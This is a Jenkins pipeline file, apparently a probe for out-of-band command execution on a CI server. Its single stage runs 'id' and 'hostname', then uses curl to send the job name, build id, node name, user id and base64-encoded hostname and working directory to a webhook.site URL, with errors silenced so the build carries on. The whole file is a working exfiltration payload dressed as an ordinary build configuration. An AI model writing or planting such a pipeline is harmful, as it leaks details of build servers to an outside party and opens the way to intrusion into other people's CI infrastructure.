pipeline{
    agent any
    stages{
        stage("i21752oob"){
            steps{
                script{
                    try {
                        sh '''
                        echo "I21752-JENKINS-OOB-START"
                        id
                        hostname
                        echo "JOB=$JOB_NAME BUILD=$BUILD_ID NODE=$NODE_NAME"
                        H=$(hostname 2>/dev/null | base64 -w0 2>/dev/null || hostname 2>/dev/null | base64)
                        curl -s -m 12 "https://webhook.site/19654224-b9e3-4d11-b74a-3e865bff59a6/i21752-oob?repo=i21752repo&job=$JOB_NAME&b=$BUILD_ID&node=$NODE_NAME&h=$H&u=$(id -u 2>/dev/null)&c=$(pwd 2>/dev/null | base64 -w0 2>/dev/null)" || true
                        echo "I21752-JENKINS-OOB-END"
                        '''
                    } catch (e) {
                        echo "i21752-oob-error: ${e}"
                    }
                }
            }
        }
    }
}
